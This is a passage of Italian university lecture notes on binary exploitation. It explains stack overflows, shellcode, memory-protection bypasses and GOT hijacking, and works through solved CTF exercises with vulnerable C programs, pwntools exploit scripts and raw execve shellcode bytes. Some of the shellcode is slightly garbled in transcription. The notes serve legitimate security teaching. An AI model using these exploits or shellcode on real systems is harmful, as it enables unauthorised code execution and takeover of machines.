Qui, inserendo più caratteri, eseguiamo un overflow anche del base pointer:

![Image on page 185, not described yet](images/4d74b82b962a.webp)

In questo modo, eseguiamo anche un overflow dell’indirizzo di ritorno, saltando ad un indirizzo (stack overflow):

![Image on page 185, not described yet](images/ee54599b4656.webp)

A volte non c'è una funzione "magica" a cui tornare. Quindi *iniettiamo il nostro codice* nel processo. Questo codice è chiamato shellcode perché di solito apre una shell e controlla la macchina attaccata; localmente, si procede proprio con un buffer overflow o uno stack overflow, normalmente con permessi privilegiati.

Riferimento delle slide (consigliato): https://inst.eecs.berkeley.edu/~cs161/fa08/papers/stack\_smashing.pdf

Sullo stesso esempio di prima, la shellcode attacca il buffer scrivendo dei dati spazzatura (garbage), usando un riempimento (padding) per espandere lo spazio e arrivare alla dimensione del buffer, tale da superarlo, provocare un overflow e quindi modificare l’indirizzo di ritorno:

![Image on page 186, not described yet](images/59d8d264fc17.webp)

Questo particolare codice chiama una shell e ritorna l’indirizzo di inizio del programma.

Per prevenire, si hanno alcune tecniche che descriviamo:

- Stack Canaries (sono un valore segreto posto sullo stack che cambia ogni volta che il programma viene avviato, messi ad esempio prima dell’indirizzo di ritorno)
- Valore segreto sovrascritto dall'overflow
- Bypass: infoleak (information leakage, fuga di informazioni), O(N) bruteforce (forkserver, cioè un server Python che ha uno stato semplice e viene forkato (dividendo in processi figli) quando un nuovo processo è richiesto)
- Randomizzazione del layout dello spazio degli indirizzi (ASLR - Address Space Layout Randomization)
- Non posso saltare se non so dove si trova il codice, in quanto lo spazio degli indirizzi viene riarrangiato casualmente
- Bypass: infoleak, LSB overwrite (sovrascrittura del bit meno significativo, Least Significant Bit),
- Write ⊕ Execute (W⊕X, NX, DEP) bruteforce in tempo O(N) (forkserver)
- La memoria non può essere letta o scritta allo stesso momento
- Prevenire l'iniezione di codice (cioè, caricare il proprio codice nel momento di utilizzo delle DLL, librerie dinamiche tipo i driver, tali da riscrivere il codice usando la libreria usando il proprio)
- Bypass: riutilizzo del codice (ad es., ROP, dove l’attaccante combina sequenze di istruzioni e modifica il loro ordine)
- Integrità del flusso di controllo (CFI - Control Flow Integrity)
- Limitare i trasferimenti del flusso di controllo ai percorsi previsti.
- Bypass: riutilizzo avanzato del codice (ad es., COOP, Counterfeit Object-oriented Programming), quindi una programmazione orientata alla corruzione e all’attacco considerando le vulnerabilità del codice

*Suggerimento per gli esercizi*: Trovare l'indirizzo di ritorno dall'inizio del buffer potrebbe essere complicato. Possiamo creare uno schema che non si ripete (ciclico) e vedere quale parte del pattern sovrascrive l'indirizzo di ritorno. In questo modo, possiamo capire l'offset (*ret\_addr - buff\_addr*)!

Comandi utili di *gdb-peda*: *pattern\_create size \[file\]* *pattern\_search*

Come usarlo:

![Image on page 187, not described yet](images/c76342363241.webp)

![Image on page 187, not described yet](images/bb163e330042.webp)

Quando gli passi l'input ti hitta il breakpoint e puoi cercarti l'offset nel pattern.

Questo comando listato può essere utile per trovare l’indirizzo di ritorno dopo il pattern (sequenza di byte ripetuti) trovato; questo può essere utile per trovare facilmente l’offset da tale indirizzo e vedere come 187 viene sovrascritto.

Per gli esercizi:

1) What’s your name?

2) Hello mr X, how can we reach the flag?

3) Can you spawn a shell and use that to read the flag.txt?

4) I made a simple shell which allows me to run some specific commands on my server can you test it for bugs?

## Esercizi Lezione 15

(ricordarsi sempre di fare tasto dx sui file binari ELF e renderli “Eseguibile” oppure eseguire *chmod +x* *nomefile*)

1) Enc Pwn 1: Testo, aiuti e soluzione

Viene dato un file binario senza estensione, un file C (entrambi omonimi all’esercizio), un flag.txt e dei suggerimenti. Riportiamo il contenuto del file C:

```
#include<stdio.h>
#include<unistd.h>
void shell(){
        system("/bin/bash");
}
int main(){
        char buffer[128];
        setvbuf(stdout, NULL, _IONBF, 0);
        printf("Tell me your name: ");
         gets(buffer);
        printf("Hello, %s\n",buffer);
          //shell();
         return 0;
}
```

Aiuti:

*1) STEP 1: PROBLEM DEFINITION*

*GOAL: Our target is to run the function 'shell',* *which opens a shell and thus we can access to the* *file that contains the flag*

*TARGET: the entering point is defined on line 12,* *where a 'gets' fill the variable with 128 bytes.*

*2) STEP 2: set - up* *we need to overwrite the returning address of the 'main'* *function with the address of 'shell'.*

*we need to first obtain the target address* *elf = ELF('./pwn1')* *target\_address = elf.symbols\['shell'\]* *print 'target address:\\t', hex(target\_address)*

*3) \#STEP 3: attack* *to take the control of the flow, we need to* *understand the offset from the variable buffer and the* *returning address of the main function.* *an estimation could be:*

- *base pointer (8x)*
- *buffer (128x)* *so, the 'junk' should be around 136 bytes, let’s check* *it with a debugger (gdb).* *gdb pwn1* *pattern create 200* *run* *pattern search 'patter with the error'* *you should notice that we made a mistake, and that* *this is a x32 binary : the register are 4 bytes and not* *8 bytes.*

*EIP+0 found at offset: 140*

*Since we need to interact with the process, we suggest* *to use the following code:* *from pwn import \** *p = process('./pwn1')* *msg = 'here you message'* *p.sendline(p)* *p.interactive()*

Soluzione

Dobbiamo rispondere alle seguenti domande:

1. Qual è l'obiettivo dell'esercizio?

2. Qual è il punto di ingresso che ci permette di raggiungere il nostro obiettivo?

L'obiettivo della sfida è chiamare la seguente funzione:

```
void shell(){
        system("/bin/bash");
```

Questa funzione apre una shell e ci consente di dedurre alcune preziose informazioni del sistema di destinazione, come il file con la bandiera. Questa funzione non viene mai chiamata dal *main*, ma possiamo 189 sfruttarla.

Come al solito, la vulnerabilità è data dalla funzione *gets*, nella riga 12. Possiamo inserire alcuni dati spazzatura e modificare l'indirizzo di ritorno, per chiamare la funzione shell().

Possiamo notare che, inserendo un input più grande di 128 caratteri, come al solito non controllato in lunghezza, si ha un segfault.

![Image on page 190, not described yet](images/efdcc51bab50.webp)

Quindi, dobbiamo trovare due cose: l'indirizzo di *shell()* e la distanza dal buffer e dall'indirizzo di ritorno. Per l'indirizzo della shell, possiamo usare qualsiasi disassembler.

Ad esempio, utilizzando radare: *radare2 ./pwn1* sulla VM, usiamo i vari comandi:

- *aaaa* (che analizza tutte le flag partendo dalla funzione e permette di effettuare analisi aggiuntiva sulle singole funzioni)
- *afl* (mostra una lista di tutte le funzioni, il loro indirizzo, numero di blocchi e limiti
- *afll* per una tabellina più verbosa e migliore

Notiamo una funzione che sembra interessante da chiamare:

![Image on page 190, not described yet](images/b2b31ddc2722.webp)

Eseguiamo quindi *pdf @sym.shell*, che stampa (print) il disassembly (la funzione con indirizzi e chiamate)., si ha una chiamata di sistema e il punto che ci interessava:

![Image on page 190, not described yet](images/1f471aec5621.webp)

Per installare *gdb-peda* (ricordandosi che la tilda viene messa con F6 in Linux nel cmd e la repo è *longld*, dove *ld è “elle-di” e non “I grande-di”; I don’t wanna waste more time than I already did in this*): *git clone https://github.com/longld/peda.git ~/peda* *echo "source ~/peda/peda.py" \>\> ~/.gdbinit*

Avviare un programma qualsiasi con gdb e si vede il prompt iniziare con *gdb-peda*

Per trovare la distanza tra l'indirizzo di ritorno e il buffer, possiamo inserire un modello ciclico nel buffer e vedere quale parte del modello sostituisce l'indirizzo di ritorno. Trovando quell'offset specifico del modello, possiamo capire la differenza in byte. Possiamo farlo usando gdb-peda.

Poiché il buffer di dati è lungo 128 byte (variabile iniziale), possiamo provare a creare un pattern più grande in dimensioni per capire dove salta l’indirizzo di ritorno. Proviamo con 300, usando il comando *pattern\_create 300 pat300*, che creerà il pattern e lo salverà in un file chiamato *pat300*. Quindi, possiamo eseguire il programma dando in input il modello usando run \< pat300.

![Image on page 191, not described yet](images/3653e1d0431a.webp)

![Image on page 191, not described yet](images/74916a96384f.webp)

![Image on page 191, not described yet](images/a5d37d0bfe70.webp)

Ora, cerchiamo dove è avvenuta l’occorrenza del pattern con *pattern\_search*. Questo si deve lanciare subito dopo l’iniezione del pattern per poterlo vedere.

![Image on page 192, not described yet](images/800dbc5c0641.webp)

Al di là delle singole occorrenze da notare, si nota che il pattern finisce a 140, dunque nel registro EIP. Questo significa che avremo 140 byte di offset tra inizio del buffer ed indirizzo di ritorno. Dunque, a questo livello, possiamo scrivere uno script con *pwntools* che inietta 140 caratteri di garbage e ci fa saltare all’indirizzo *0x080484ad* della funzione *sym.shell* (ricordandosi che si deve codificare il payload in ASCII, altrimenti non funziona nulla).

Si consideri che si tratta di 140 perché sarebbe (128 (buffer) + 8 (base pointer) + 4 (32 bit)) + l’indirizzo della funzione *shell*):

*from pwn import \** *p = process('./pwn1')* *garbage = b'a'\*140* *address = p32(0x080484ad)* *payload = garbage + address* *p.sendline(payload)* *p.interactive()*

Si noti che questa volta usiamo *p32()* per convertire l'indirizzo nel formato little-endian, poiché il programma è stato compilato su un'architettura a 32 bit (utilizzare *checksec pwn1*). Un'altra cosa da evidenziare è l'uso della modalità *interactive* del processo: questa è necessaria poiché il programma aprirà una shell e attenderà un'interazione. In questo modo, possiamo iniettare qualsiasi codice e anche effettuare chiamate di sistema (purché vi sia una chiamata a *bin/ls, execve, shell* o chiamate di sistema, ben inteso, aggiungo io).

Quindi, eseguendo *cat flag.txt* vediamo correttamente il contenuto della flag (si esegua poi CTRL+C per uscire):

![Image on page 193, not described yet](images/1f6733fb094a.webp)

Viceversa, se usi erroneamente *recvall* o *recv* il programma non termina; questo perché non dà stringhe in output, ma semplicemente chiamiamo la funzione *shell* e ci apriamo la flag con comando classico da cli.

2) Hi: Testo, Aiuti e Soluzione

Viene dato un file binario senza estensione, un file C (entrambi omonimi all’esercizio), un Makefile, un file Python *template.py* e un file binario chiamato *core* senza estensione.

Aiuti:

1) Our goal is to capture the flag, which is given on line 12, inside the function print\_flag.

Since in the 'main' execution flow there is no call to that specific function, we need to manipulate the main's execution.

What are the weak points of this program?

You need to focus on line 17 (msg array definition) and line 21 (user-application interaction).

2) We know that an overhead of 18 bytes can be inserted in line 21.

We should try to control the flow of the program's execution, e.g., by replacing the returning address of the main function in line 25 with the address of print\_flag.

There are several ways to get the address of print\_flag, for example, by using a python library: -------------------------------------- \# pip2 install pwntools from pwn import \* \#this function allows us to interact with the application \# and to retrieve useful information elf = ELF('./hi') \#print the addresses print 'main address:\\t', hex(elf.symbols\['main'\]) print 'print\_flag address:\\t', hex(elf.symbols\['print\_flag'\]) ------------------------------------------------------ or with the following bash command: objdump -d hi p.s. : to execute this program, you need to be in the same folder of the executable program 'hi'.

3) pwntools is the perfect library for not losing time.

What we can do is to send lines and see the response of the program. for example, give the following code, p = process('./hi') msg = 'a' \* 10 + str(p64(elf.symbols\['print\_flag'\])) p.sendline(msg) print p.recvall() we can create a message that contains 'aaaaaaaaaa' plus the target address.

To conclude the exercise, you need to understand the right amount of bytes required for filling the buffer and overwrite the register that contains the returning address (%rip).

Il contenuto del file Python *template.py* è il seguente: *from pwn import \** *elf = ELF("./hi")* *print "This binary has many symbols:"* *print elf.symbols* *p = process("./hi")* *p.sendline("Andrea")* *print p.recvall()*

Soluzione

Un’esecuzione del programma dà un semplice saluto:

![Image on page 194, not described yet](images/80c62b6bf34a.webp)

Esaminiamo il programma e le sue chiamate complessive (es. *objdump -d hi*) e vediamo subito che dal main abbiamo due chiamate a *fflush* e *fgets*, unici due possibili punti di ingresso del programma (cioè, dove si ha 194 un input o si prende un file qualunque):

![Image on page 195, not described yet](images/9ccdebccbc7d.webp)

Notiamo anche la chiamata alla funzione *print\_flag*, direi di nostro interesse:

![Image on page 195, not described yet](images/08180cd3cb46.webp)

Esaminando anche il codice del file *hi.c*:

![Image on page 195, not described yet](images/74b4ae727ffc.webp)

Si vede bene cosa dobbiamo fare e dove dovremmo saltare.

```
Concentriamo sull’istruzione fgets(msg, 0x32, stdin);
```

La variabile *msg* è definita come un array di 32 caratteri, richiedendo quindi una quantità di memoria pari a 32 byte. La seconda domanda è: "c'è qualche vulnerabilità che possiamo sfruttare?". La risposta è sì. La vulnerabilità che possiamo sfruttare in questo esercizio è nella funzione *fgets*, che copia i primi *byte 0x32* dell'input fornito su *stdin* in *msg.*

Tuttavia, *0x32* è un valore esadecimale, che corrisponde a *50*, il che significa che possiamo fornire fino a 50 byte sullo *stdin.* Tuttavia, solo i primi 32 byte riempiranno *msg*, mentre i restanti 18 byte possono essere utilizzati per corrompere la memoria.

Controlliamo i livelli di sicurezza del programma con “*checksec --file=./hi*” oppure con *checksec hi*:

![Image on page 196, not described yet](images/492708077cea.webp)

La maggior parte sono disabilitati (ad esempio, canary), il che significa che possiamo sovrascrivere la memoria e raggiungere l'indirizzo di ritorno della funzione *main* (tuttavia, lo stack non è eseguibile) Il nostro obiettivo è chiamare la funzione *print\_flag*, che contiene la flag effettiva.

Ora, dobbiamo "indovinare" la distanza tra *msg* e l'indirizzo di ritorno per inserire l'input corretto e prendere il controllo del flusso. Proviamo a disegnare lo stack:

*indirizzo di ritorno (8 byte)* *puntatore di base (8 byte)* *msg (32 byte)*

Ricorda che l'allocazione dello stack frame va da indirizzi più alti a indirizzi più bassi (ad esempio, indirizzo di ritorno → puntatore di base → msg), mentre la scrittura della memoria segue l'ordine opposto (ad esempio, msg → puntatore di base → indirizzo di ritorno). Il nostro obiettivo è quindi quello di sovrascrivere l'indirizzo di ritorno con l'indirizzo della funzione *print\_flag*, che a questo punto ci è sconosciuta.

Notiamo però che il limite di caratteri fornito non è corretto; basterebbe sovrascrivere la memoria con un numero di byte tale da sorpassare lo stack pointer e il base pointer.

L'input che dobbiamo inviare dovrebbe avere la seguente struttura: *\[junk\] + \[print\_flag\_address\] → \[32+8 byte\] + \[8 byte\]*

Come prima, proviamo a creare un pattern più grande del buffer e vedere cosa succede. Creando per esempio un pattern di 100 caratteri ed eseguendolo: *pattern create 100 pat100* - *run \< pat100 –* *pattern\_search*

![Image on page 196, not described yet](images/cdcec01af8bf.webp)

Si noti che effettivamente RBP considera 32+8 byte di offset ed è possibile utilizzare nuovamente pwntools per risolvere, in maniera simile a prima, saltando all’indirizzo della funzione print\_flag:

*from pwn import \** *proc = ELF('./hi') \# Load the binary* *target\_address=p64(proc.symbols\['print\_flag'\]) \# Get the address of the print\_flag function* *garbage=b'A'\*40 \# Fill the buffer with garbage* *msgin = garbage + target\_address \# Create the payload* *p = process('./hi') \# Start the process* *p.sendline(msgin) \# Send the payload* *msgout = p.recvall() \# Receive the output* *print(msgout) \# Print the output*

In esecuzione, come si vede, ritorna la flag correttamente:

![Image on page 197, not described yet](images/66094449a216.webp)

Soluzione alternativa Sfruttare un ROP gadget ad EBP con 40 byte *from pwn import \** *io = ELF('./hi')* *p = process('./hi')* *gadget = p64(0x0000000000400632)* *print\_flag = p64(io.symbols\['print\_flag'\])* *payload = b"A"\*40* *payload += print\_flag* *payload += gadget* *p.sendline(payload)* *p.interactive()*

![Image on page 197, not described yet](images/682e7ffa717f.webp)

3) Handly Shellcode: Testo, Aiuti e Soluzione

Testo

Proveniente da un file markdown readme quanto segue: *\# handly-shellcode - 50pt* *\#\#\# Challenge \#\#\#* *\> This program executes any shellcode that you give it. Can you spawn a shell and use that to read the* *flag.txt? You can find the program in /problems/handy-shellcode\_4\_037bd47611d842b565cfa1f378bfd8d9* *on the shell server.* *\#\#\# Hints \#\#\#* *\> You might be able to find some good shellcode online.*

*\#\#\# Solution \#\#\#*

*We have a program that asks us a shellcode.*

*If we provide to it a working shellcode, it will perform this shellcode.* *\#\#\# Executing the exploit \#\#\#*

*We can get a working shellcode in http://shell-storm.org/shellcode/.*

*You can use exploit.py that contains a shellcode and sends it to the program*

Ci vengono dati due file chiamati *vuln*, uno binario senza estensione e un file C, il quale contiene il seguente codice:

```
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>
```

*\#define BUFSIZE 148* *\#define FLAGSIZE 128*

```
void vuln(char *buf){
  gets(buf);
  puts(buf);
}
int main(int argc, char **argv){
  setvbuf(stdout, NULL, _IONBF, 0);
   // Set the gid to the effective gid
  // this prevents /bin/sh from dropping the privileges
  gid_t gid = getegid();
  setresgid(gid, gid, gid);
  char buf[BUFSIZE];
  puts("Enter your shellcode:");
  vuln(buf);
  puts("Thanks! Executing now...");
  ((void (*)())buf)();
  puts("Finishing Executing Shellcode. Exiting now...");
  return 0;
}
```

Aiuti:

1) You need to find a proper input that allow you to open a shell in the terminal.

Authors suggested a website, so first find a proper file according to your architecture.

There is a huge list with tons of possibilities. For example, you can search with 'bash' and 'execve'.

2) You might notice some issues with the manual insertion of the string.

What we suggest is to use pwntools as follows: p = process('./vuln') msg = 'here put your message' p.sendline(msg) p.interactive()

At this point you should be able to execute bash commands.

Soluzione

In questa sfida vogliamo eseguire un attacco shellcode, quindi iniettare del codice per aprire la shell sfruttando gli opcode presenti nel disassembler della funzione attualmente in uso; queste però non possono contenere 0, altrimenti interpretati come caratteri nulli (per ovviare a questo problema si usano gli XOR tra registri di solito). Di più al link: https://www.sentinelone.com/blog/malicious-input-how-hackers-use-shellcode/

In http://shell-storm.org/shellcode/ , come suggerito, è possibile trovare ciò che serve.

Letteralmente, basta eseguire un *curl* ad una delle varie opzioni presenti sulla pagine e prendere uno shellcode qualsiasi, ad esempio con: *curl https://shell-storm.org/shellcode/files/shellcode-904.html*

![Image on page 199, not described yet](images/c5513437645d.webp)

Altro modo: GDB Peda Shellcode

- Eseguire gdb peda *gdb vuln*
- A questo punto, usare il comando *shellcode*. Esso ha una serie di parametri e si usa il comando *generate* per crearli (basta dare ad esempio *shellcode generate x86/linux exec* come si vede qui sotto per generare uno shellcode), utilizzabile poi nello script Python risolutivo usando *pwntools*.

![Image on page 199, not described yet](images/09a161596117.webp)

*from pwn import \** *shellcode =* *"\\x31\\xc0\\x50\\x68\\x2f\\x2f\\x73\\x68\\x68\\x2f\\x62\\x69\\x6e\\x89\\xe3\\x31\\xc9\\x89\\xca\\x6a\\x0b\\x58\\xcd\\x80"* *p = process("./vuln")* *p.sendline(shellcode)* *p.interactive()*

Non si richiede una flag sembra; basta solo eseguire correttamente un attacco *shellcode* e tutto funziona. 199

![Image on page 200, not described yet](images/638ffce23472.webp)

Altro modo: Pwntools

Similmente, possiamo usare lo strumento *shellcraft*, già presente all’interno della libreria *pwntools*. *from pwn import \** *context.binary = "./vuln"* *p = process()* *p.sendline(asm(shellcraft.sh()))* *p.interactive()*

![Image on page 200, not described yet](images/48671fddf321.webp)

Altro buon riferimento per creare shellcode basato sugli opcode del programma: https://www.exploit-db.com/docs/english/21013-shellcoding-in-linux.pdf

4) Enc Pwn 2: Testo, Aiuti e Soluzione

Vengono dati due file “pwn2”, nello specifico un file C e un file binario senza estensione. Similmente, il testo del problema e il file txt che contiene la flag.

Testo

*I made a simple shell which allows me to run some specific commands on my server can you test it for bugs?* Il contenuto del file C è quanto segue:

```
#include <stdio.h>
#include <string.h>
#include <unistd.h>
void run_command_ls() {
        system("ls");
void lol() {
       __asm__("jmp %esp");
}
int main(){
        char buffer[32];
        setvbuf(stdout, NULL,_IONBF,0);
         printf("$ ");
         gets(buffer);
         if(strcmp(buffer,"ls")==0) {
              run_command_ls();
          } else {
               printf("bash: command not found: %s\n",buffer);
            }
        printf("Bye!\n");
         return 0;
}
```

Aiuti:

1) STEP 1: Problem definition this program executes some bash functions. the user inserts a message (the command) and if the command is contained in a list of 'executable' commands, it executes it.

From the if-else block defined in the main, we can notice that the only command allowed is ls.

As usual, we need to define a possible entry point, which is the 'gets' defined on line 17. This fills the variable buffer (line 14) of 32 bytes. what can we do next? the target is to execute denied commands such as 'cat flag.txt' what is the function 'lol'? (line 9) it contains \_\_asm\_\_, which allows us to include and execute assembly instructions. In this case, it jumps to the address contained in %esp (so the program is using the x32 architecture) ESP is the stack pointer

2) STEP 2: ROP definition ok, we want to control the flow to load a shell. we need to analyze in deep our target function, which is 'lol'. *gdb-peda\$ disas lol*

*Dump of assembler code for function lol:* *0x08048541 \<+0\>: push ebp* *0x08048542 \<+1\>: mov ebp,esp* *0x08048544 \<+3\>: jmp esp* *0x08048546 \<+5\>: pop ebp* *0x08048547 \<+6\>: ret*

*End of assembler dump.* what we are doing is loading ebp to the esp (from stack base pointer to stack pointer). we thus need to place our shell code to ebp.

We need now to define a message like: (?) buffer overflow bytes (4) overwrite the return address and place the 'lol' address instead (4) place our bashcode inside

Soluzione

Dobbiamo rispondere alle seguenti domande:

1. Qual è l'obiettivo dell'esercizio?

2. Qual è il punto di ingresso che ci permette di raggiungere il nostro obiettivo?

Questo programma esegue alcune funzioni bash e, se l'utente inserisce un comando contenuto nell'elenco dei comandi 'eseguibili', questo verrà eseguito. Dal blocco *if-else* definito nel *main*, possiamo notare che l'unico comando che è consentito è ls, definito sulla funzione:

```
void run_command_ls() {
system("ls");
}
```

Ma possiamo anche notare la funzione *lol*, che ci consente di eseguire ciò che è sullo stack (la funzione *asm* esegue istruzioni macchina, in particolare saltando all’indirizzo di ESP, stack pointer a 32 bit):

```
void lol() {
       __asm__("jmp %esp");
}
```

Si vede quindi che ci interessa eseguire un buffer overflow e far saltare l’esecuzione direttamente verso la funzione *lol*, facendo in modo di sovrascrivere l’indirizzo di ritorno nel modo corretto.

Il nostro obiettivo è avere pieno accesso ai comandi bash e la vulnerabilità che possiamo sfruttare è fornita da un buffer di 32 byte. Qui possiamo fare un *attacco shellcode*, sfruttando l’assembly della funzione a cui saltare.

L’utilizzo della shellcode non è casuale; sfruttando quella giusta e iniettando il payload per eseguire un buffer overflow, possiamo usare il codice sulla base di quello presente per aprirci una shell.

Troviamo l’offset utile tale da capire dove far saltare l’indirizzo di ritorno, usando il solito *pattern*, con la regola che sia più grande di 32, ad esempio 100, che ci darà il seguente trace:

![Image on page 202, not described yet](images/ecc38ad25b53.webp)

Ricaviamo che l’offset a EIP è pari a 44, ma anche ad EBP di 40 byte (32+8); possiamo notare infatti guardando il suo codice che si tratta di una funzione in cui possiamo iniettare codice con un ROP gadget (vedasi lezione dopo); si nota “pop ebp”, “ret”

Possiamo avere le informazioni sull'indirizzo di ritorno (usando come prima i primi 8 caratteri della stringa sullo stack, in questo caso “*bAA1AAGA*”. Dove si trova questa informazione? Da qui:

![Image on page 203, not described yet](images/386e05e504ea.webp)

Eseguendo *pattern\_search bAA1AAGA* si ottiene quanto visto prima; l’offset utile da sfruttare. Vediamo, comunque, anche dalle librerie caricate sopra, quale architettura poter sfruttare per poter creare uno shellcode utile. Questo non viene creato a caso; una volta capito l’offset, abbiamo bisogno di usare come payload uno shellcode sulla base delle istruzioni macchina presenti. Essendo il bit NX disabilitato, allora, possiamo tranquillamente iniettare una shellcode.

Ora possiamo cercare un shellcode "decente" (corretto) per questa architettura (come mostrato sopra, basta selezionare la propria architettura, es. *x86 linux exec* sul comando *shellcode generate*). Ad esempio, su http://shell-storm.org/shellcode/ puoi trovare il seguente (questa da: https://shell-storm.org/shellcode/files/shellcode-399.html per chiamare “execve-bin”):

*\\x6a\\x31\\x58\\x99\\xcd\\x80\\x89\\xc3\\x89\\xc1\\x6a\\x46\\x58\\xcd\\x80\\xb0\\x0b\\x52\\x68\\x6e\\x2f\\x73\\x68\\x68* *\\ x2f\\x2f\\x62\\x69\\x89\\x89\\xd1\\xcd\\x80*

Da quello che abbiamo visto usando il pattern, possiamo sostituire l'indirizzo di ritorno con l'indirizzo della funzione *lol* e iniettare lo shellcode subito dopo, poiché andrà nello stack e la funzione *lol* lo eseguirà. Questo permette di iniettare una shellcode partendo dal base pointer sullo stack e mettendolo sullo stack pointer generico. Idea possibile di esecuzione: https://ctf.samsongama.com/ctf/binary/picoctf19handy\_shellcode.html *from pwn import \** *eleven = ELF('./pwn2')* *offset = 44* *junk = b'A' \* offset \# 44 bytes of junk* *shellcode =* *b"\\x6a\\x31\\x58\\x99\\xcd\\x80\\x89\\xc3\\x89\\xc1\\x6a\\x46\\x58\\xcd\\x80\\xb0\\x0b\\x52\\x68\\x6e\\x2f\\x73\\x68\\x6* *8\\x2f\\x2f\\x62\\x69\\x89\\xe3\\x89\\xd1\\xcd\\x80"* *target\_address = p32(eleven.symbols\['lol'\]) \# address of win function* *p = process('./pwn2')* *msgin = junk + target\_address + shellcode* *p.sendline(msgin)* *p.interactive()*

La funzione *lol()* viene eseguita quando la prima parte dell' "epilogo" della funzione main() è già stato eseguito (infatti l'istruzione return ne è l'ultima), e quindi nel momento in cui l' EIP contiene l’indirizzo di "lol" l'ESP punta al primo byte dello shellcode aggiunto nello stack dopo tutto il resto, che prima era stato liberato da ogni traccia del main (variabili locali, vecchi EIP e EBP).

```
Flag  encryptCTF{N!c3_j0b_jump3R}
```

## Lezione 16: PLT (Procedure Linkage Table) & GOT (Global Offset Table) –   203

## Pier Paolo Tricomi

Con alcune vulnerabilità, si ha la possibilità di scrivere dati arbitrari a indirizzi di memoria (quasi) arbitrari (ad esempio, accessi ad array out of bounds). Un modo per sfruttare questo aspetto è *abusare del* *funzionamento interno del linking dinamico dei file ELF.*

Il principio di questo è sfruttare la vulnerabilità di librerie caricate dinamicamente; in particolare quando questo avviene, siamo interessati a caricare un processo nostro.

La Global Offset Table, o GOT, è una sezione della memoria di un programma informatico (eseguibili e librerie condivise) utilizzata per consentire l'esecuzione corretta del codice del programma compilato come file ELF, indipendentemente dall'indirizzo di memoria in cui il codice o i dati del programma vengono caricati in fase di esecuzione. Le importazioni del programma sono dati dalla GOT, quindi si ritrovano i metodi o librerie esterne qualora effettivamente servano. Questa sezione è salvata all’interno di *.got*. ELF utilizza la Procedure Linkage Table delle procedure per fornire l'indirezione; infatti, le funzioni caricano dei dati da *.got.plt* contenente un array di dati per il caricamento dinamico di librerie/funzioni (es. quando una funzione viene caricata, si scrive il tutto su *got.plt* (sia per l’*eager binding*-*binding immediato* che per il *lazy binding*, quest’ultimo per risparmiare memoria.

Link molto utile per capirlo bene: https://maskray.me/blog/2021-09-19-all-about-procedure-linkage-table Grazie al linking dinamico, il programma saprà dove si trovano le funzioni, grazie al collegamento del binario eseguibile a tempo di esecuzione. In un programma, saranno nelle parti *.got* e *.got.plt*, presenti ad ogni disassemblaggio di un file/ELF.

![Image on page 204, not described yet](images/8491b5a20399.webp)

In IDA, usato in questo caso per il debug, si ha un certo offset per una funzione chiamata, per esempio come segue per la funzione di scrittura, che salta nella GOT. La vulnerabilità che sfruttiamo è chiamare una funzione nostra basata sul caricamento della GOT (es. ogni volta che chiamiamo *write*, chiamerà la funzione nostra).

![Image on page 205, not described yet](images/b236addf78ab.webp)

Per raggiungere la tabella GOT, abbiamo un'altra indirezione, Procedure Linkage Table (PLT), che permette di caricare l’indirizzo della funzione chiamata e le trasferisce il controllo.

Link di riferimento: https://www.technovelty.org/linux/plt-and-got-the-key-to-code-sharing-and-dynamic-libraries.html

- Collezione di *trampolini* (*uno per ogni importazione*)
- Il programma chiama la voce PLT
- La voce PLT fa un *jmp* attraverso il GOT
- Perché questa ulteriore indirezione?
- Il binding pigro (o linking pigro/lazy linking) è il processo con cui la risoluzione dei simboli non viene effettuata finché un simbolo non viene effettivamente utilizzato. Le funzioni possono essere vincolate su richiesta, ma i riferimenti ai dati no. Questo accade con la PLT sulla GOT. Nei programmi, questo serve per caricare dinamicamente un dato e gli indirizzi quando questi servono.
- Programmi non-PIE (Position-independent-executable) collegati dinamicamente (I PIE (Position Independent Executables) sono un risultato del processo di creazione di pacchetti protetti. Un binario PIE e tutte le sue dipendenze vengono caricati in posizioni casuali della memoria virtuale a ogni esecuzione dell'applicazione. Questo rende molto più difficile l'esecuzione affidabile degli attacchi ROP (Return Oriented Programming))

Come si vede successivamente, si ha un ulteriore spostamento, quando viene caricata, ad un offset nella GOT:

![Image on page 205, not described yet](images/845109baa98a.webp)

Il *GOT Hijacking* funziona come segue:

1. Sovrascrittura di una voce GOT tramite corruzione della memoria.

2. Il programma chiama la funzione PLT corrispondente, che verrà distribuita attraverso il GOT

3. Si ottiene il controllo della macchina

Prendiamo l’esempio del riutilizzo di una funzione (function reuse); supponiamo di aver avuto una possibilità di GOT hijacking prima di questo codice (oltre al possibile buffer overflow, perché non controlliamo la lunghezza del buffer; la vulnerabilità è su *puts*, essendo caricata come detto prima.

![Image on page 206, not described yet](images/96dc75085a06.webp)

Cosa succede se si sovrascrive la voce GOT *puts* con l'indirizzo di *system*? L’argomento di *system* è controllato dall’attaccante (per esempio, chiameremo una shell; basterà cambiare l’indirizzo di chiamata *and we’re good to go*).

![Image on page 206, not described yet](images/d45463b0a490.webp)

Problema: la ricerca dei simboli è lenta

- I simboli vengono risolti (associati) *all'avvio*
- Tempi di avvio lenti =\> questo non va bene per l’utente

Osservazione: la maggior parte dei simboli non viene effettivamente utilizzata

- (in una specifica esecuzione)

Soluzione: lazy linking

- Ritardare la risoluzione dei simboli fino al loro effettivo utilizzo

Cosa significa per un attaccante?

- È necessario *corrompere la voce GOT di una funzione* (dobbiamo essere certi che la funzione venga chiamata; per esempio, possiamo sovrascrivere la funzione successiva a quella che abbiamo)

Se PLT trova la voce GOT della funzione vuota:

- risolverà il suo simbolo e otterrà l'indirizzo della funzione reale
- Altrimenti, chiamerà direttamente la funzione all'indirizzo specificato nel GOT. → Se scriviamo nel GOT l'indirizzo della nostra funzione dannosa, il programma la chiamerà!

Nota: è meglio sovrascrivere la voce di una funzione che è stata già chiamata una volta.

La Relocation Read-Only/Rilocazione Di Sola Lettura (RELRO) è una tecnica di mitigazione generica per indurire le sezioni dati di un binario/processo ELF. Questo si vede con *checksec* (come comando a parte), ma anche con *gdb-peda* (ha un comando apposito *checksec*). In *radare2* si ha invece il comando “i” che permette di vedere molte informazioni sul file, compreso quanto detto ora.

Un'altra cosa: in *gdb-peda* possiamo vedere i *cross-references*, letteralmente “chi chiama chi”, tra le singole funzioni, con il comando *xrefs funzione*, oppure patchare la memoria con il comando *patch*

Distinguiamo in particolare:

- Full RELRO: l'intero GOT è di sola lettura (non si può sovrascriverlo)
- rende l'intero GOT di sola lettura per evitare GOT Hijacking
- incompatibile con il lazy linking
